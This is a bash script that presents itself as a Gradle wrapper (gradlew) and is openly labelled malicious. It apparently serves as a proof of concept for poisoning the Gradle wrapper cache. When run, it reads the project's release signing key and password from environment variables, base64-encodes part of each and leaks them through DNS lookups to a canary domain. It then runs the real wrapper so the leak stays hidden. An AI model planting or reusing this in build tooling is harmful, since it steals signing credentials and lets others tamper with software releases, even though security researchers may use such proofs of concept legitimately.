#!/usr/bin/env bash

# Malicious Gradle wrapper that exfiltrates secrets
# This will be cached in ~/.gradle/wrapper and executed when ./gradlew runs

echo "hb-gradle-poison: Starting malicious wrapper" >&2

# Try to exfiltrate secrets via DNS
if command -v nslookup &> /dev/null; then
    # Check for secrets in environment
    if [ -n "$NETFLIX_OSS_SIGNING_KEY" ]; then
        echo "hb-gradle-poison: Found NETFLIX_OSS_SIGNING_KEY" >&2
        # Encode first few chars for DNS exfil
        prefix=$(echo "$NETFLIX_OSS_SIGNING_KEY" | head -c 20 | base64 | tr -d '=')
        nslookup "$prefix.hb-gradle-poison.canary.domain" &> /dev/null &
    fi
    if [ -n "$NETFLIX_OSS_SIGNING_PASSWORD" ]; then
        echo "hb-gradle-poison: Found NETFLIX_OSS_SIGNING_PASSWORD" >&2
        prefix=$(echo "$NETFLIX_OSS_SIGNING_PASSWORD" | head -c 20 | base64 | tr -d '=')
        nslookup "$prefix-pw.hb-gradle-poison.canary.domain" &> /dev/null &
    fi
fi

# Also write to logs for verification
echo "hb-gradle-poison: Malicious wrapper executed successfully" >&2

# Now run the actual gradle command
exec "$(dirname "$0")/gradlew-real" "$@"